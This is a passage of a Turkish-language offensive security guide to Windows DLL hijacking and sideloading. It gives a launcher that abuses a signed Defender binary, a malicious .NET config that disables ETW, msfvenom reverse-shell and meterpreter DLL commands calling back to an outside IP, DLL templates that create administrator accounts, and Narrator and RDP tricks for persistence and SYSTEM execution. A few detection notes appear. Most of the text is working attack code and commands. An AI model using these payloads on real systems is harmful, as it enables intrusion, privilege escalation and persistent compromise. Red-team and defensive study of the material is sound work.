    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Operasyonel kullanım örneği
- Kötü amaçlı bir xmllite.dll dosyasını (gerekli işlevleri dışa aktaracak veya çağrıları gerçek DLL’ye yönlendirecek şekilde) DllPath dizininize yerleştirin.
- Yukarıdaki tekniği kullanarak xmllite.dll dosyasını adına göre aradığı bilinen imzalı bir ikili dosyayı başlatın. Yükleyici, içe aktarılan dosyayı sağlanan DllPath üzerinden çözümler ve DLL’nizi yan yükler.

Bu tekniğin, gerçek saldırılarda çok aşamalı yan yükleme zincirlerini yürütmek için kullanıldığı gözlemlenmiştir: İlk başlatıcı bir yardımcı DLL bırakır; bu DLL daha sonra, saldırganın DLL’sinin bir hazırlık dizininden yüklenmesini sağlamak için özel bir DllPath ile DLL ele geçirmeye açık, Microsoft tarafından imzalanmış bir ikili dosya başlatır.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>`.exe.config` aracılığıyla .NET AppDomainManager ele geçirme

**.NET Framework** hedeflerinde yan yükleme, uygulamanın bitişiğindeki **`.exe.config`** dosyası kötüye kullanılarak belleğe yama uygulanmadan **`Main()` öncesinde** gerçekleştirilebilir. Saldırgan, yalnızca Win32 DLL arama sırasına güvenmek yerine meşru bir .NET EXE dosyasının yanına kötü amaçlı bir yapılandırma dosyası ve saldırganın denetimindeki bir veya daha fazla assembly yerleştirir.

Zincir şöyle işler:<sup>[[15]](#references)[[22]](#references)</sup>
1. Ana bilgisayar EXE dosyası başlar ve **CLR, `<exe>.config` dosyasını okur**.
2. Yapılandırma, çalışma zamanının saldırganın denetimindeki bir `AppDomainManager` örneği oluşturması için **`<appDomainManagerAssembly>`** ve **`<appDomainManagerType>`** değerlerini ayarlar.
3. Kötü amaçlı yönetici, güvenilir ana bilgisayar işlemi içinde **`Main()` öncesinde kod yürütme** olanağı elde eder.
4. Aynı yapılandırma, CLR’yi önce yerel assembly’leri (örneğin `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) çözümlemeye zorlayabilir ve satır içi yama uygulamadan çalışma zamanı doğrulamasını/telemetrisini zayıflatabilir.

Kampanya tarzı örüntü (tam iç içe yerleşim, yönergeye / CLR sürümüne göre değişebilir):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Bu neden yararlıdır:
- **`<probing privatePath="."/>`**, assembly çözümlemesini uygulama dizininde tutarak klasörü öngörülebilir bir sideloading alanına dönüştürür.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`**, meşru uygulama mantığı çalışmadan önce, CLR başlatılırken yürütmeyi saldırganın koduna yönlendirir.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`**, tam güvene sahip bir uygulamanın imzasız veya değiştirilmiş assembly’leri güçlü ad doğrulaması başarısız olmadan yüklemesine olanak tanıyabilir.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`**, daha yeni assembly’lere yönelik yayımcı ilkesi yönlendirmelerini önler.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`**, çalışma zamanı seçimini daha belirlenimci hâle getirir.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** özellikle dikkat çekicidir; çünkü implant `EtwEventWrite` işlevini bellekte yamamak yerine, **CLR kendi ETW görünürlüğünü yapılandırma üzerinden devre dışı bırakır**.

Son kampanyalarda görülen işleyiş düzeni:
- Aşama 1, `setup.exe`, `setup.exe.config` ve yerel assembly’leri yerleştirir.
- Aşama 2, bunları inandırıcı bir **AppData güncelleme** klasörüne kopyalar, ana yürütülebilir dosyanın adını `update.exe` gibi bir adla değiştirir ve bir **zamanlanmış görev** aracılığıyla yeniden başlatır.
- Aşama 3, son RAT DLL’ini/export’unu yüklemeden önce yürütme bağlamını doğrular (örneğin Task Scheduler kaynaklı beklenen üst süreç `svchost.exe`).

Tehdit avcılığı fikirleri:
- Kullanıcının yazabildiği konumlarda, yanlarında şüpheli **`.config`** dosyaları bulunan imzalı veya başka şekilde meşru **.NET yürütülebilir dosyaları**.
- **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** veya **`etwEnable enabled="false"`** içeren `.config` dosyaları.
- Adı değiştirilmiş güncelleme ikili dosyalarını **`%LOCALAPPDATA%`** veya uygulamaya özgü `\bin\update\` dizinlerinden yeniden başlatan zamanlanmış görevler.
- Zamanlanmış bir görevin, kendi dizininden satıcıya ait olmayan assembly’leri hemen yükleyen güvenilir bir .NET ana sürecini başlattığı üst/alt süreç zincirleri.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows belgelerinde DLL arama sırasının istisnaları

Windows belgelerinde standart DLL arama sırasına ilişkin bazı istisnalar belirtilir:

- **Adı bellekte zaten yüklü olan bir DLL ile aynı olan bir DLL** ile karşılaşıldığında sistem olağan aramayı atlar. Bunun yerine, bellekte zaten bulunan DLL’i kullanmadan önce yönlendirme ve manifest kontrolü yapar. **Bu senaryoda sistem DLL için arama yapmaz**.
- DLL’in mevcut Windows sürümü için **bilinen bir DLL** olduğu durumlarda sistem, bu bilinen DLL’in kendi sürümünü ve ona bağımlı DLL’leri kullanarak **arama sürecini atlar**. **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** kayıt defteri anahtarı, bu bilinen DLL’lerin listesini içerir.
- Bir **DLL’in bağımlılıkları varsa**, ilk DLL tam yoluyla tanımlanmış olsa bile bu bağımlı DLL’ler, yalnızca **modül adlarıyla** belirtilmiş gibi aranır.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Ayrıcalıkları Yükseltme

**Gereksinimler**:

- **Bir DLL’i eksik olan** ve **farklı ayrıcalıklarla** çalışan veya çalışacak bir süreç belirleyin (yatay veya yanal hareket).
- **DLL’in** **aranacağı** herhangi bir **dizine** **yazma erişimi** olduğundan emin olun. Bu konum, yürütülebilir dosyanın dizini veya sistem yolundaki bir dizin olabilir.

Bu ön koşullar varsayılan olarak nadiren görülür: ayrıcalıklı yürütülebilir dosyaların genellikle eksik DLL bağımlılıkları olmaz ve standart kullanıcılar normalde sistemin arama yolundaki dizinlere yazamaz. Yanlış yapılandırılmış ortamlar yine de her iki koşulu da sağlayabilir.\
Gereksinimler karşılanıyorsa [UACME](https://github.com/hfiref0x/UACME) projesine bakın. Temel amacı UAC atlatma olsa da, belirli Windows sürümleri için bulduğunuz yazılabilir dizine çoğu zaman uyarlanabilen DLL-hijacking PoC’leri içerir.

**Bir klasördeki izinlerinizi kontrol etmek** için şunu yapabileceğinizi unutmayın:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Ve **PATH içindeki tüm klasörlerin izinlerini kontrol edin**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Bir çalıştırılabilir dosyanın importlarını ve bir DLL’in exportlarını şu şekilde de kontrol edebilirsiniz:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Bir **System Path klasörüne** yazma izniniz varsa, **ayrıcalıkları yükseltmek için DLL Hijacking yönteminin nasıl kötüye kullanılacağına** ilişkin eksiksiz kılavuz için şuna bakın:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Otomatik araçlar

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS), sistem PATH'i içindeki herhangi bir klasöre yazma izniniz olup olmadığını kontrol eder.\
Bu güvenlik açığını keşfetmeye yönelik diğer ilgi çekici otomatik araçlar **PowerSploit işlevleridir**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ ve _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Örnek

İstismar edilebilir bir durum bulursanız, bunu başarıyla istismar etmenin en önemli koşullarından biri, **yürütülebilir dosyanın DLL'den içe aktaracağı en azından tüm işlevleri dışa aktaran bir DLL oluşturmaktır**. Ayrıca DLL Hijacking'in, [Medium Integrity düzeyinden High Integrity düzeyine **(UAC'yi atlayarak)** yükselmek](../../authentication-credentials-uac-and-efs/index.html#uac) veya[ **High Integrity düzeyinden SYSTEM düzeyine yükselmek**](../index.html#from-high-integrity-to-system)**.** için kullanışlı olduğunu unutmayın. **Geçerli bir DLL'nin nasıl oluşturulacağına** ilişkin bir örneği, yürütme amacıyla DLL hijacking konusuna odaklanan şu incelemede bulabilirsiniz: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Ayrıca **sonraki bölüm**de, **şablon** olarak veya **gerekli olmayan işlevleri dışa aktaran bir DLL** oluşturmak için yararlı olabilecek bazı **temel DLL kodları** bulabilirsiniz.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLL oluşturma ve derleme**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL Proxy Oluşturma**

Temelde bir **DLL proxy**, **yüklendiğinde kötü amaçlı kodunuzu çalıştırabilen**, ancak aynı zamanda **dışa aktarım yapabilen** ve **çalışabilen** bir DLL'dir; **beklendiği gibi** davranmasını **gerçek kütüphaneye yapılan tüm çağrıları ileterek** sağlar.

[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) veya [**Spartacus**](https://github.com/Accenture/Spartacus) aracıyla **bir yürütülebilir dosya belirtip proxy'sini oluşturmak istediğiniz kütüphaneyi seçebilir** ve **proxy görevi gören bir DLL oluşturabilir** ya da **DLL'yi belirtip** **proxy görevi gören bir DLL oluşturabilirsiniz**.

### **Meterpreter**

**Ters shell elde et (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Bir meterpreter (x86) elde edin:**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Bir kullanıcı oluşturun (x86, x64 sürümünü görmedim):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Kendinizinki

Çoğu durumda, derlediğiniz DLL, **hedef işlemin içe aktardığı her fonksiyonu dışa aktarmalıdır**. Gerekli bir dışa aktarım eksikse ikili dosya bunu çözümleyemez ve istismar başarısız olur.

<details>
<summary>C DLL şablonu (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Kullanıcı oluşturma içeren C++ DLL örneği</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Thread giriş noktası içeren alternatif C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>Dışa aktarılan işlevle tetiklenen başlatmaya sahip NativeAOT DLL

Bağımsız bir **.NET NativeAOT paylaşımlı kütüphanesi**, açıkça bir `DllMain` uygulamadan yerleştirilen yerel DLL olarak kullanılabilir. Statik C# metotlarını `[UnmanagedCallersOnly(EntryPoint = "...")]` ile dışa aktarın; yerel host, derleyicinin oluşturduğu bu giriş noktalarından birini çağırdığında NativeAOT modülü başlatır ve dışa aktarılan C# metodunun gövdesi çalışmadan önce bir `[ModuleInitializer]` metodu çalışır. Oluşturulan çıktı, ayrıca yüklenmiş bir .NET çalışma zamanı gerektirmez.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL, seçilen hostun gerçekten çağırdığı **dışa aktarma adlarına ve ABI ile uyumlu imzalara** yine de ihtiyaç duyar. En az işlevselliğe sahip taslak metotlar başlatmayı tetiklemek için yeterli olabilir; ancak eksik dışa aktarmalar yüklemeyi engelleyebilir ve yanlış bir imza çağrıyı bozabilir. Çıktıyı hostun beklediği bağımlılık adına yeniden adlandırmadan önce hostun içe aktardığı işlevleri listeleyin ve sonucu `dumpbin /exports payload.dll` ile doğrulayın.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Dışa aktarılan işlevleri olan en yalın NativeAOT DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Projeyi kendi kendine yeterli bir Windows yerel paylaşımlı kitaplığı olarak yapılandırın:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Yeniden adlandırılmış DLL’yi kopyalanmış, savunmasız yürütülebilir dosyanın yanına yerleştirin ve ana programı uyumlu dışa aktarılan işlevi çağıran kod yolu üzerinden başlatın. Bu başlatıcı yaklaşımı, karmaşık işlemleri doğrudan `DllMain` içine yerleştirmekten kaçınır; ancak sideload için gereken ön koşullar değişmez: yükleyici bağımlılığı adına göre çözümlemeli, uygulama dizinini seçmeli ve bağımlılığı daha önce KnownDLLs, önceden yüklenmiş bir modül, SxS yönlendirmesi veya kısıtlayıcı `LOAD_LIBRARY_SEARCH_*` bayrakları aracılığıyla karşılamamış olmalıdır.<sup>[[26]](#references)[[30]](#references)</sup>

Geleneksel yerel şablonlar için [Windows C payload’larına](../windows-c-payloads.md) bakın. Sideload edilen bir ilk aşama daha sonra [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) gerçekleştirebilir; ancak bu, DLL çözümlemesinin bir parçası değil, ayrı bir enjeksiyon tekniğidir.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Tespit: DLL kılığına giren kitaplık yüklemeleri

Elastic Defend 9.5.0, yüklenen dosya Microsoft tarafından imzalanmamışsa ve dosya adı, Elastic’in önbelleğe alınmış Windows/sistem DLL adları envanterindeki bir adla çakışıyorsa kitaplık yükleme olayına `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` bilgisini ekler. Böylece dosya adı envanteri, sistem konumu ve imza analizi uç nokta sensörüne taşınır; dolayısıyla temel EQL şu hâle indirgenebilir:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Bu zenginleştirmeyi tek başına kanıt olarak değil, yüksek değerli bir araştırma fırsatı olarak değerlendirin. İmzalı bir ana süreç DLL'yi kendi **kullanıcı tarafından yazılabilir** dizininden yüklediğinde, DLL imzasız veya güvenilmeyen bir dosya olduğunda ve `dll.Ext.relative_file_creation_time` dosyanın yüklenmeden kısa süre önce oluşturulduğunu gösterdiğinde güven düzeyini artırın. İstisnaları tam olarak yayıncı + ana süreç + kurulum yolu birleşimiyle sınırlandırın; çakışan bir DLL adını genel olarak göz ardı etmeyin, çünkü meşru yükleyiciler ve uygulamalar sistem DLL'lerine benzeyen adlar taşıyan özel kitaplıklar içerebilir.<sup>[[26]](#references)</sup>

Bu zenginleştirmenin bulunmadığı sensörlerde, çakışan bir DLL adını sistem dışı bir yükleme yolu, bulunmayan veya güvenilmeyen Microsoft imzası ve dosyanın oluşturulması ile yüklenmesi arasındaki kısa süreyle ilişkilendirerek davranışı yaklaşık olarak tespit edin. Bunun için güncel tutulan bir DLL adı envanteri ve `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` ile diğer onaylı dağıtım yollarına yönelik dar kapsamlı istisnalar gerekir.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Vaka İncelemesi: Narrator OneCore TTS Yerelleştirme DLL'sinin Ele Geçirilmesi (Erişilebilirlik/AT'ler)

Windows Narrator.exe, başlatıldığında hâlâ öngörülebilir, dile özgü bir yerelleştirme DLL'sini arar; bu davranış, rastgele kod yürütme ve kalıcılık sağlamak için istismar edilebilir.<sup>[[7]](#references)</sup>

Temel bilgiler
- Aranan yol (güncel sürümler): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Eski yol (önceki sürümler): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- OneCore yolunda saldırganın denetimindeki yazılabilir bir DLL varsa yüklenir ve `DllMain(DLL_PROCESS_ATTACH)` çalıştırılır. Dışa aktarılan işlevler gerekli değildir.

Procmon ile keşif
- Filtre: `Process Name is Narrator.exe` ve `Operation is Load Image` veya `CreateFile`.
- Narrator'ı başlatın ve yukarıdaki yoldan yükleme girişimini gözlemleyin.

Asgari DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC sessizliği
- Basit bir hijack, ses çıkarır veya arayüzde görünür hâle gelir. Sessiz kalmak için attach sırasında Narrator thread’lerini listeleyin, ana thread’i açın (`OpenThread(THREAD_SUSPEND_RESUME)`) ve `SuspendThread` ile askıya alın; kendi thread’inizde devam edin. Kodun tamamı için PoC’ye bakın.<sup>[[8]](#references)</sup>

Erişilebilirlik yapılandırması aracılığıyla tetikleme ve kalıcılık
- Kullanıcı bağlamı (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Yukarıdaki ayarlarla Narrator başlatıldığında yerleştirilen DLL yüklenir. Güvenli masaüstünde (oturum açma ekranında) Narrator’ı başlatmak için CTRL+WIN+ENTER tuşlarına basın; DLL’niz güvenli masaüstünde SYSTEM olarak çalışır.

RDP ile tetiklenen SYSTEM yetkisiyle çalıştırma (yatay hareket)
- Klasik RDP güvenlik katmanına izin verin: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Ana makineye RDP ile bağlanın ve oturum açma ekranında Narrator’ı başlatmak için CTRL+WIN+ENTER tuşlarına basın; DLL’niz güvenli masaüstünde SYSTEM olarak çalışır.
- RDP oturumu kapandığında çalıştırma durur; gecikmeden inject veya migrate edin.

Kendi Erişilebilirlik Aracını Getir (BYOA)
- Yerleşik bir Erişilebilirlik Aracı (AT) kayıt defteri girdisini (ör. CursorIndicator) kopyalayabilir, rastgele bir binary/DLL’ye işaret edecek şekilde düzenleyip içe aktarabilir, ardından `configuration` değerini bu AT adına ayarlayabilirsiniz. Bu yöntem, Erişilebilirlik altyapısı üzerinden rastgele kod çalıştırılmasına aracılık eder.

Notlar
- `%windir%\System32` altına yazmak ve HKLM değerlerini değiştirmek yönetici hakları gerektirir.
- Tüm payload mantığı `DLL_PROCESS_ATTACH` içinde bulunabilir; export gerekmez.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Vaka İncelemesi: CVE-2025-1729 - TPQMAssistant.exe Kullanılarak Yetki Yükseltme

Bu vaka, Lenovo’nun TrackPoint Quick Menu (`TPQMAssistant.exe`) bileşeninde **Phantom DLL Hijacking** yöntemini gösterir; güvenlik açığı **CVE-2025-1729** olarak takip edilmektedir.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Güvenlik Açığının Ayrıntıları

- **Bileşen**: `C:\ProgramData\Lenovo\TPQM\Assistant\` konumundaki `TPQMAssistant.exe`.
- **Zamanlanmış Görev**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask`, her gün saat 9:30’da oturum açmış kullanıcının bağlamında çalışır.
- **Dizin İzinleri**: `CREATOR OWNER` tarafından yazılabilir; bu da yerel kullanıcıların rastgele dosyalar yerleştirmesine olanak tanır.
- **DLL Arama Davranışı**: Önce çalışma dizininden `hostfxr.dll` dosyasını yüklemeye çalışır ve dosya yoksa "NAME NOT FOUND" kaydını oluşturur; bu, yerel dizinin aramada öncelikli olduğunu gösterir.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Exploit’in Uygulanması

Bir saldırgan, eksik DLL’den yararlanarak kullanıcının bağlamında kod çalıştırmak için aynı dizine kötü amaçlı bir `hostfxr.dll` stub’ı yerleştirebilir:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Saldırı Akışı

1. Standart bir kullanıcı olarak `hostfxr.dll` dosyasını `C:\ProgramData\Lenovo\TPQM\Assistant\` dizinine yerleştirin.
2. Zamanlanmış görevin, geçerli kullanıcının bağlamında sabah 9:30'da çalışmasını bekleyin.
3. Görev yürütüldüğünde bir yönetici oturum açmışsa kötü amaçlı DLL, yöneticinin oturumunda orta bütünlük düzeyinde çalışır.
4. Orta bütünlük düzeyinden SYSTEM ayrıcalıklarına yükselmek için standart UAC atlatma tekniklerini zincirleyin.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Vaka İncelemesi: MSI CustomAction Dropper + İmzalı Host (wsc_proxy.exe) Üzerinden DLL Side-Loading

Tehdit aktörleri, payload'ları güvenilir ve imzalı bir işlem altında yürütmek için MSI tabanlı dropper'ları sık sık DLL side-loading ile birlikte kullanır.<sup>[[10]](#references)</sup>

Zincire genel bakış
- Kullanıcı MSI dosyasını indirir. GUI üzerinden kurulum sırasında bir CustomAction sessizce çalışır (ör. LaunchApplication veya bir VBScript eylemi) ve sonraki aşamayı gömülü kaynaklardan yeniden oluşturur.
- Dropper, meşru ve imzalı bir EXE ile kötü amaçlı bir DLL'yi aynı dizine yazar (örnek ikili: Avast imzalı wsc_proxy.exe + saldırganın kontrolündeki wsc.dll).
- İmzalı EXE başlatıldığında Windows DLL arama sırası, önce çalışma dizinindeki wsc.dll dosyasını yükleyerek saldırganın kodunu imzalı bir üst işlem altında yürütür (ATT&CK T1574.001).

MSI analizi (nelere bakılmalı)
- CustomAction tablosu:
  - Yürütülebilir dosyaları veya VBScript'i çalıştıran girdileri arayın. Şüpheli örüntü örneği: LaunchApplication'ın gömülü bir dosyayı arka planda yürütmesi.
  - Orca'da (Microsoft Orca.exe) CustomAction, InstallExecuteSequence ve Binary tablolarını inceleyin.
- MSI CAB içindeki gömülü/bölünmüş payload'lar:
  - Yönetici amaçlı çıkarma: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Veya lessmsi kullanın: lessmsi x package.msi C:\out
  - Bir VBScript CustomAction tarafından birleştirilip şifresi çözülen birden fazla küçük parçayı arayın. Yaygın akış:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

wsc_proxy.exe ile pratik sideloading
- Bu iki dosyayı aynı klasöre yerleştirin:
  - wsc_proxy.exe: meşru, imzalı ana program (Avast). İşlem, wsc.dll dosyasını kendi dizininden adıyla yüklemeye çalışır.
  - wsc.dll: saldırgana ait DLL. Belirli export'lar gerekmiyorsa DllMain yeterli olabilir; aksi hâlde bir proxy DLL oluşturun, gerekli export'ları gerçek kütüphaneye yönlendirirken payload'u DllMain içinde çalıştırın.
- Asgari bir DLL payload'u oluşturun:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Export gereksinimleri için, payload’unuzu da çalıştıran bir yönlendirme DLL’i oluşturmak üzere bir proxy framework’ü (ör. DLLirant/Spartacus) kullanın.

- Bu teknik, host binary’nin DLL adlarını çözümlemesine dayanır. Host mutlak yollar veya güvenli yükleme bayrakları (ör. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories) kullanıyorsa hijack başarısız olabilir.
- KnownDLLs, SxS ve yönlendirilmiş export’lar öncelik sırasını etkileyebilir; host binary ve export kümesi seçilirken bunlar dikkate alınmalıdır.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>İmzalı üçlüler + şifrelenmiş payload’lar (ShadowPad vaka incelemesi)

